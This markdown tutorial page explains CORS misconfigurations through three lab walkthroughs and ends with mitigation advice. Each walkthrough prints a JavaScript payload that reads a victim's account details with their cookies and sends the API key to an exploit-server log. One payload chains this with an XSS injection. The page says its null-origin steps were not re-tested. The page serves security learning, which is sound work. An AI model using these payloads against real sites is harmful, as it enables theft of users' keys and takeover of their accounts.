[Home](../README.md) / [All topics](README.md) / Browser attacks

# Cross-origin resource sharing (CORS)

> **In plain words:** Rules that decide which other websites may read a site's data.

Browsers keep websites in separate rooms so they can't read each other's letters. CORS is the polite way to open a door between two rooms. Some sites open it for everybody, and that's where we walk in.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [Quick test list](#quick-test-list) · [Labs](#labs) · [Internal sites without login](#internal-sites-without-login) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (3)</b></summary>

1. [Basic origin reflection](#lab-basic-origin-reflection)
2. [Trusted null origin](#lab-trusted-null-origin)
3. [Trusted insecure protocols](#lab-trusted-insecure-protocols)

</details>

## So, what is it?

- The **same-origin policy** lets a site send requests to another site but normally stops it from reading the reply.
- **CORS** relaxes this rule in a controlled way, using response headers.
- If CORS is set up badly, a malicious site can read private data.

CORS does not protect against [CSRF](23-csrf.md).

| Header | Meaning |
|---|---|
| `Origin` (request) | The site making the request |
| `Access-Control-Allow-Origin` | The site allowed to read the reply |
| `Access-Control-Allow-Credentials: true` | Cookies may be included |

## Impact: why should you care?

An open door between two rooms can mean:

- A malicious site reads the victim's private data, such as API keys.
- Stolen tokens can lead to account takeover.
- Internal sites can be read through an employee's browser.

## Quick test list

Change the `Origin` header to each of these and check whether the reply allows it:

1. Any random site
2. `null`
3. A name that **starts** with the site's domain
4. A name that **ends** with the site's domain

## Labs

Three labs, three doors that were left open.

In each lab, the goal is to get the administrator's API key.

### Lab: Basic origin reflection

**Your goal:** Get the administrator's API key.

**The method:** The server copies any `Origin` into its reply, so every site is "trusted":

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://malicious-website.com
Access-Control-Allow-Credentials: true
```

**Let's do it, step by step**

1. Log in and send the `/accountDetails` request to Repeater.
2. Add an `Origin` header with any domain. The reply allows it.
3. Put this on the exploit server and deliver it:

```html
<script>
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
req.withCredentials = true;
req.send();
function reqListener() {
  location='/log?key='+this.responseText;
}
</script>
```

4. Open the access log, copy the API key and submit it.

### Lab: Trusted null origin

**Your goal:** Get the administrator's API key.

**The method:** The site allows `Origin: null`. A sandboxed iframe sends exactly that value.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. In Repeater, add `Origin: null` to `/accountDetails`. The reply allows it.
2. Put this on the exploit server and deliver it:

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
req.withCredentials = true;
req.send();
function reqListener() {
  location='https://YOUR-EXPLOIT-SERVER.exploit-server.net/log?key='+encodeURIComponent(this.responseText);
}
</script>"></iframe>
```

3. Copy the API key from the log and submit it.

### Lab: Trusted insecure protocols

**Your goal:** Get the administrator's API key.

**The method:** The site trusts all its subdomains, even over plain HTTP. One of them has XSS, so your script runs from a trusted place.

**Let's do it, step by step**

1. In Repeater, test `Origin: http://stock.YOUR-LAB-ID.web-security-academy.net`. The reply allows it.
2. Click **Check stock**. It opens that HTTP subdomain.
3. Test `productId=<script>alert(1)</script>`. It has XSS.
4. Put this on the exploit server and deliver it:

```html
<script>
document.location="http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true); req.withCredentials = true; req.send(); function reqListener() {location='https://YOUR-EXPLOIT-SERVER.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1"
</script>
```

5. Copy the API key from the log and submit it.

**In real life** no XSS is needed if someone can intercept the victim's traffic:

1. The victim makes any plain HTTP request.
2. The attacker redirects it to `http://trusted-subdomain.vulnerable-website.com`.
3. The attacker answers with a page that contains a CORS request.
4. The browser sends it to the main site from the trusted origin, and the page reads the reply.

## Internal sites without login

Without `Access-Control-Allow-Credentials: true`, cookies are not sent, so an attacker usually gets only public content. Internal sites are the exception:

```http
GET /reader?url=doc1.pdf
Host: intranet.normal-website.com
Origin: https://normal-website.com
```

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
```

An employee who visits a malicious site can become a bridge into the internal network.

## Mitigation: how do we fix it?

Decide who gets a key, and check it every time:

- **Allow only trusted sites.** Never copy the `Origin` header without checking it.
- **Do not allow `null`.**
- **Avoid `*` on internal networks.**
- **Protect the server too.** CORS only guides browsers, so keep authentication and session checks in place.

---

### Before you go

If someone tells you "CORS protects us from CSRF", you can now explain why it doesn't. Next, a rumour in the family.

Previous: [Clickjacking](24-clickjacking.md) | Next: [Prototype pollution](26-prototype-pollution.md)
